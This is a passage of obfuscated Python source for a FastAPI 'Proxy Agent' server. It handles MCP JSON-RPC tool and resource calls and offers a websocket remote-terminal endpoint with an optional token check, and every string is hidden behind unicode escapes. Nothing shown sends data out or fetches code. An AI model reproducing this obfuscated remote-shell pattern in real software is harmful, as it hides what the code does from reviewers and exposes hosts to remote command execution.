        return Response(status_code=202)
    O0_var_2201 = request.headers.get(codecs.decode('\\u006d\\u0063\\u0070\\u002d\\u0070\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u002d\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape'))
    if O0_var_2201 and O0_var_2201 not in MCP_PROTOCOL_VERSIONS:
        return _mcp_error(O0_var_2199, -32000, codecs.decode('\\u0055\\u006e\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u0070\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u0020\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u003a\\u0020', 'unicode_escape') + str(O0_var_2201), 400)
    O0_var_2202 = O0_var_2201 == MCP_MODERN_VERSION
    O0_var_2203 = request.headers.get(codecs.decode('\\u006d\\u0063\\u0070\\u002d\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'))
    if O0_var_2203 and O0_var_2203 != O0_var_2200:
        return _mcp_error(O0_var_2199, -32020, codecs.decode('\\u0048\\u0065\\u0061\\u0064\\u0065\\u0072\\u004d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'), 400)
    O0_var_2204 = O0_var_2197.get(codecs.decode('\\u0070\\u0061\\u0072\\u0061\\u006d\\u0073', 'unicode_escape'))
    if O0_var_2204 is None:
        O0_var_2204 = {}
    if not isinstance(O0_var_2204, dict):
        return _mcp_error(O0_var_2199, -32602, codecs.decode('\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0070\\u0061\\u0072\\u0061\\u006d\\u0073', 'unicode_escape'), 200)
    O0_var_2205 = request.headers.get(codecs.decode('\\u006d\\u0063\\u0070\\u002d\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'))
    if O0_var_2205:
        O0_var_2206 = O0_var_2204.get(codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')) if O0_var_2200 == codecs.decode('\\u0074\\u006f\\u006f\\u006c\\u0073\\u002f\\u0063\\u0061\\u006c\\u006c', 'unicode_escape') else O0_var_2204.get(codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape')) if O0_var_2200 == codecs.decode('\\u0072\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0073\\u002f\\u0072\\u0065\\u0061\\u0064', 'unicode_escape') else None
        if O0_var_2206 is not None and O0_var_2205 != O0_var_2206:
            return _mcp_error(O0_var_2199, -32020, codecs.decode('\\u0048\\u0065\\u0061\\u0064\\u0065\\u0072\\u004d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'), 400)
    try:
        if O0_var_2200 == codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u0069\\u007a\\u0065', 'unicode_escape'):
            O0_var_2207 = O0_var_2204.get(codecs.decode('\\u0070\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u0056\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')) or MCP_PROTOCOL_VERSIONS[-1]
            O0_var_2208 = O0_var_2207 if O0_var_2207 in MCP_PROTOCOL_VERSIONS else MCP_PROTOCOL_VERSIONS[-1]
            if O0_var_2207 == MCP_MODERN_VERSION:
                O0_var_2202 = True
            O0_var_2209 = {codecs.decode('\\u0070\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u0056\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_2208, codecs.decode('\\u0063\\u0061\\u0070\\u0061\\u0062\\u0069\\u006c\\u0069\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): _mcp_server_capabilities(), codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u0049\\u006e\\u0066\\u006f', 'unicode_escape'): _mcp_server_info()}
            return _mcp_success(O0_var_2199, O0_var_2209, O0_var_2202)
        if O0_var_2200 == codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u002f\\u0064\\u0069\\u0073\\u0063\\u006f\\u0076\\u0065\\u0072', 'unicode_escape'):
            O0_var_2209 = {codecs.decode('\\u0070\\u0072\\u006f\\u0074\\u006f\\u0063\\u006f\\u006c\\u0056\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u0073', 'unicode_escape'): list(MCP_PROTOCOL_VERSIONS), codecs.decode('\\u0063\\u0061\\u0070\\u0061\\u0062\\u0069\\u006c\\u0069\\u0074\\u0069\\u0065\\u0073', 'unicode_escape'): _mcp_server_capabilities(), codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u0049\\u006e\\u0066\\u006f', 'unicode_escape'): _mcp_server_info()}
            return _mcp_success(O0_var_2199, O0_var_2209, True)
        if O0_var_2200 == codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'):
            return _mcp_success(O0_var_2199, {}, O0_var_2202)
        if O0_var_2200 == codecs.decode('\\u0074\\u006f\\u006f\\u006c\\u0073\\u002f\\u006c\\u0069\\u0073\\u0074', 'unicode_escape'):
            O0_var_2209 = {codecs.decode('\\u0074\\u006f\\u006f\\u006c\\u0073', 'unicode_escape'): _mcp_public_tools(), codecs.decode('\\u0074\\u0074\\u006c\\u004d\\u0073', 'unicode_escape'): 0, codecs.decode('\\u0063\\u0061\\u0063\\u0068\\u0065\\u0053\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065', 'unicode_escape')}
            return _mcp_success(O0_var_2199, O0_var_2209, O0_var_2202)
        if O0_var_2200 == codecs.decode('\\u0074\\u006f\\u006f\\u006c\\u0073\\u002f\\u0063\\u0061\\u006c\\u006c', 'unicode_escape'):
            O0_var_2210 = O0_var_2204.get(codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'))
            if not isinstance(O0_var_2210, str) or not O0_var_2210:
                raise _McpInvalidParams(codecs.decode('\\u004d\\u0069\\u0073\\u0073\\u0069\\u006e\\u0067\\u0020\\u0074\\u006f\\u006f\\u006c\\u0020\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'))
            O0_var_2211 = O0_var_2204.get(codecs.decode('\\u0061\\u0072\\u0067\\u0075\\u006d\\u0065\\u006e\\u0074\\u0073', 'unicode_escape'))
            if O0_var_2211 is None:
                O0_var_2211 = {}
            O0_var_2212, O0_var_2213 = await _mcp_call_tool(O0_var_2210, O0_var_2211)
            return _mcp_success(O0_var_2199, _mcp_tool_result(O0_var_2212, O0_var_2213), O0_var_2202)
        if O0_var_2200 == codecs.decode('\\u0072\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0073\\u002f\\u006c\\u0069\\u0073\\u0074', 'unicode_escape'):
            O0_var_2209 = {codecs.decode('\\u0072\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0073', 'unicode_escape'): _mcp_public_resources(), codecs.decode('\\u0074\\u0074\\u006c\\u004d\\u0073', 'unicode_escape'): 0, codecs.decode('\\u0063\\u0061\\u0063\\u0068\\u0065\\u0053\\u0063\\u006f\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0070\\u0072\\u0069\\u0076\\u0061\\u0074\\u0065', 'unicode_escape')}
            return _mcp_success(O0_var_2199, O0_var_2209, O0_var_2202)
        if O0_var_2200 == codecs.decode('\\u0072\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0073\\u002f\\u0072\\u0065\\u0061\\u0064', 'unicode_escape'):
            O0_var_2214 = O0_var_2204.get(codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'))
            O0_var_2215 = _MCP_RESOURCE_MAP.get(O0_var_2214) if isinstance(O0_var_2214, str) else None
            if O0_var_2215 is None:
                raise _McpInvalidParams(codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0072\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u003a\\u0020', 'unicode_escape') + str(O0_var_2214))
            O0_var_2212, O0_var_2213 = await _mcp_call_tool(O0_var_2215[codecs.decode('\\u005f\\u0074\\u006f\\u006f\\u006c', 'unicode_escape')], {})
            if O0_var_2213:
                return _mcp_error(O0_var_2199, -32603, codecs.decode('\\u0052\\u0065\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u0020\\u0072\\u0065\\u0061\\u0064\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'))
            O0_var_2216 = json.dumps(O0_var_2212, ensure_ascii=False, default=str)
            O0_var_2209 = {codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u0073', 'unicode_escape'): [{codecs.decode('\\u0075\\u0072\\u0069', 'unicode_escape'): O0_var_2214, codecs.decode('\\u006d\\u0069\\u006d\\u0065\\u0054\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape'), codecs.decode('\\u0074\\u0065\\u0078\\u0074', 'unicode_escape'): O0_var_2216}]}
            return _mcp_success(O0_var_2199, O0_var_2209, O0_var_2202)
        return _mcp_error(O0_var_2199, -32601, codecs.decode('\\u004d\\u0065\\u0074\\u0068\\u006f\\u0064\\u0020\\u006e\\u006f\\u0074\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u003a\\u0020', 'unicode_escape') + str(O0_var_2200), 200)
    except _McpInvalidParams as exc:
        return _mcp_error(O0_var_2199, -32602, str(exc), 200)
    except Exception as exc:
        Logger.error(codecs.decode('\\u005b\\u004d\\u0043\\u0050\\u005d\\u0020\\u5de5\\u5177\\u8c03\\u7528\\u5f02\\u5e38\\u003a\\u0020', 'unicode_escape') + str(exc))
        return _mcp_error(O0_var_2199, -32603, codecs.decode('\\u0049\\u006e\\u0074\\u0065\\u0072\\u006e\\u0061\\u006c\\u0020\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), 200)

@app.get(codecs.decode('\\u002f\\u0068\\u0065\\u0061\\u006c\\u0074\\u0068', 'unicode_escape'))
async def O0_fn_109():
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u0062\\u0075\\u0067', 'unicode_escape'): Config.DEBUG, codecs.decode('\\u0074\\u0069\\u006d\\u0065\\u0073\\u0074\\u0061\\u006d\\u0070', 'unicode_escape'): int(time.time()), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): Config.AGENT_VERSION}

@app.get(codecs.decode('\\u002f', 'unicode_escape'))
async def O0_fn_110():
    return {codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0050\\u0072\\u006f\\u0078\\u0079\\u0020\\u0041\\u0067\\u0065\\u006e\\u0074', 'unicode_escape'), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): Config.AGENT_VERSION, codecs.decode('\\u0065\\u006e\\u0064\\u0070\\u006f\\u0069\\u006e\\u0074\\u0073', 'unicode_escape'): {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0068\\u0065\\u0061\\u006c\\u0074\\u0068', 'unicode_escape'): codecs.decode('\\u002f\\u0068\\u0065\\u0061\\u006c\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u0064\\u006f\\u0063\\u0073', 'unicode_escape'): codecs.decode('\\u002f\\u0064\\u006f\\u0063\\u0073\\u0020\\u0028\\u4ec5\\u0044\\u0045\\u0042\\u0055\\u0047\\u6a21\\u5f0f\\u0029', 'unicode_escape')}}

@app.websocket(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0077\\u0073\\u002f\\u007b\\u0070\\u0061\\u0074\\u0068\\u003a\\u0070\\u0061\\u0074\\u0068\\u007d', 'unicode_escape'))
async def O0_fn_111(websocket: WebSocket, path: str, request_id: str=Query(...), token: str=Query(None), meta: str=Query(None), incognito: str=Query(None)):
    O0_var_2217 = TerminalSessionHandler()
    O0_var_2218 = True
    if token is not None:
        O0_var_2218 = False
        O0_var_2219 = Config.ws_downgrade_token()
        if not hmac.compare_digest(token.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')), O0_var_2219.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))):
            await websocket.close(code=1008, reason=codecs.decode('\\u0041\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0049\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u0020\\u0054\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'))
            Logger.warning(codecs.decode('\\U0001f6a8\\u0020\\u005b\\u7ec8\\u7aef\\u4f1a\\u8bdd\\u0020', 'unicode_escape') + str(request_id) + codecs.decode('\\u005d\\u0020\\u8ba4\\u8bc1\\u5931\\u8d25\\uff0c\\u975e\\u6cd5\\u0020\\u0054\\u006f\\u006b\\u0065\\u006e\\uff01', 'unicode_escape'))
            return
        Logger.info(codecs.decode('\\u2705\\u0020\\u005b\\u7ec8\\u7aef\\u4f1a\\u8bdd\\u0020', 'unicode_escape') + str(request_id) + codecs.decode('\\u005d\\u0020\\u0054\\u006f\\u006b\\u0065\\u006e\\u0020\\u8ba4\\u8bc1\\u901a\\u8fc7\\u0020\\u0028\\u0048\\u0054\\u0054\\u0050\\u0053\\u0020\\u964d\\u7ea7\\u6a21\\u5f0f\\u0029', 'unicode_escape'))
    await O0_var_2217.start_session(websocket, request_id, O0_var_2218, meta_requested=meta == codecs.decode('\\u0031', 'unicode_escape'), incognito_requested=incognito == codecs.decode('\\u0031', 'unicode_escape'))

@app.exception_handler(FileOperationError)
async def O0_fn_112(request: Request, exc: FileOperationError):
    O0_var_2220 = str(exc.detail)
    O0_var_2221 = {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): O0_var_2220, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): O0_var_2220, codecs.decode('\\u0072\\u0065\\u0061\\u0073\\u006f\\u006e', 'unicode_escape'): exc.reason}
    if request.url.path == codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0066\\u0069\\u006c\\u0065\\u0072\\u0061\\u0077', 'unicode_escape'):
        O0_var_2221[codecs.decode('\\u0063\\u006f\\u006d\\u0070\\u006c\\u0065\\u0074\\u0065\\u0064', 'unicode_escape')] = False
    return JSONResponse(status_code=exc.status_code, content=O0_var_2221)

@app.exception_handler(HTTPException)
async def O0_fn_113(request: Request, exc: HTTPException):
    O0_var_2222 = {codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): exc.detail, codecs.decode('\\u0063\\u006f\\u0064\\u0065', 'unicode_escape'): exc.status_code}
    return JSONResponse(status_code=exc.status_code, content=O0_var_2222)

class NoSignalsUvicornServer(uvicorn.Server):
    codecs.decode('\\u000a\\u0020\\u0020\\u0020\\u0020\\u81ea\\u5b9a\\u4e49\\u0020\\u0055\\u0076\\u0069\\u0063\\u006f\\u0072\\u006e\\u0020\\u670d\\u52a1\\u5668\\u7c7b\\u000a\\u0020\\u0020\\u0020\\u0020\\U0001f31f\\u0020\\u6838\\u5fc3\\u6280\\u5de7\\uff1a\\u91cd\\u5199\\u4fe1\\u53f7\\u5b89\\u88c5\\u51fd\\u6570\\u3002\\u76f4\\u63a5\\u0020\\u0070\\u0061\\u0073\\u0073\\u0020\\u6389\\uff0c\\u963b\\u6b62\\u0020\\u0055\\u0076\\u0069\\u0063\\u006f\\u0072\\u006e\\u0020\\u5c1d\\u8bd5\\u5728\\u5b50\\u7ebf\\u7a0b\\u000a\\u0020\\u0020\\u0020\\u0020\\u6ce8\\u518c\\u4e3b\\u7ebf\\u7a0b\\u4e13\\u7528\\u7684\\u7cfb\\u7edf\\u4fe1\\u53f7\\uff08\\u89e3\\u51b3\\u0020\\u0056\\u0061\\u006c\\u0075\\u0065\\u0045\\u0072\\u0072\\u006f\\u0072\\u003a\\u0020\\u0073\\u0065\\u0074\\u005f\\u0077\\u0061\\u006b\\u0065\\u0075\\u0070\\u005f\\u0066\\u0064\\u0020\\u006f\\u006e\\u006c\\u0079\\u0020\\u0077\\u006f\\u0072\\u006b\\u0073\\u0020\\u0069\\u006e\\u0020\\u006d\\u0061\\u0069\\u006e\\u0020\\u0074\\u0068\\u0072\\u0065\\u0061\\u0064\\uff09\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def install_signal_handlers(self) -> None:
        pass

def _start_uvicorn_server(O0_var_2223, host, port, log_level):
    O0_var_2224 = asyncio.new_event_loop()
    asyncio.set_event_loop(O0_var_2224)
    O0_var_2225 = uvicorn.Config(app=O0_var_2223, host=host, port=port, reload=False, log_level=log_level)
    O0_var_2226 = NoSignalsUvicornServer(O0_var_2225)
    O0_var_2226.run()

def O0_fn_114(blocking: bool=False):
    Config.validate()
    O0_fn_4()
    O0_var_2227 = codecs.decode('\\u0064\\u0065\\u0062\\u0075\\u0067', 'unicode_escape') if Config.DEBUG else codecs.decode('\\u0069\\u006e\\u0066\\u006f', 'unicode_escape')
    if Config.DEBUG:
        Logger.warning(codecs.decode('\\u26a0\\ufe0f\\u0020\\u5f53\\u524d\\u5904\\u4e8e\\u0020\\u0044\\u0045\\u0042\\u0055\\u0047\\u0020\\u6a21\\u5f0f\\uff0c\\u4f46\\u7531\\u4e8e\\u91c7\\u7528\\u4e86\\u975e\\u963b\\u585e\\u540e\\u53f0\\u6302\\u8f7d\\uff0c\\u5df2\\u81ea\\u52a8\\u5173\\u95ed\\u70ed\\u91cd\\u8f7d\\u0028\\u0052\\u0065\\u006c\\u006f\\u0061\\u0064\\u0029\\u529f\\u80fd\\u3002', 'unicode_escape'))
    Logger.info(codecs.decode('\\u0020\\U0001f680\\u0020\\u004b\\u0069\\u0073\\u0061\\u006d\\u0061\\u0020\\u0041\\u0067\\u0065\\u006e\\u0074\\u0020\\u5f00\\u59cb\\u5728\\u540e\\u53f0\\u5b88\\u62a4\\u7ebf\\u7a0b\\u4e2d\\u542f\\u52a8\\u002e\\u002e\\u002e', 'unicode_escape'))
    O0_var_2228 = threading.Thread(target=_start_uvicorn_server, args=(app, Config.HOST, Config.PORT, O0_var_2227), daemon=True)
    O0_var_2228.start()
    Logger.info(codecs.decode('\\u0020\\u005b\\u002d\\u005d\\u0020\\u540e\\u53f0\\u670d\\u52a1\\u5df2\\u6210\\u529f\\u6302\\u8f7d\\uff0c\\u6b63\\u5728\\u76d1\\u542c\\u7aef\\u53e3\\u003a\\u0020', 'unicode_escape') + str(Config.PORT))
    if blocking:
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            Logger.info(codecs.decode('\\U0001f6d1\\u0020\\u6536\\u5230\\u7ec8\\u6b62\\u4fe1\\u53f7\\uff0c\\u004b\\u0069\\u0073\\u0061\\u006d\\u0061\\u0020\\u0041\\u0067\\u0065\\u006e\\u0074\\u0020\\u5b88\\u62a4\\u8fdb\\u7a0b\\u5df2\\u5b89\\u5168\\u9000\\u51fa\\u3002', 'unicode_escape'))

def cli():
    O0_fn_114(blocking=True)
if __name__ == codecs.decode('\\u005f\\u005f\\u006d\\u0061\\u0069\\u006e\\u005f\\u005f', 'unicode_escape'):
    cli()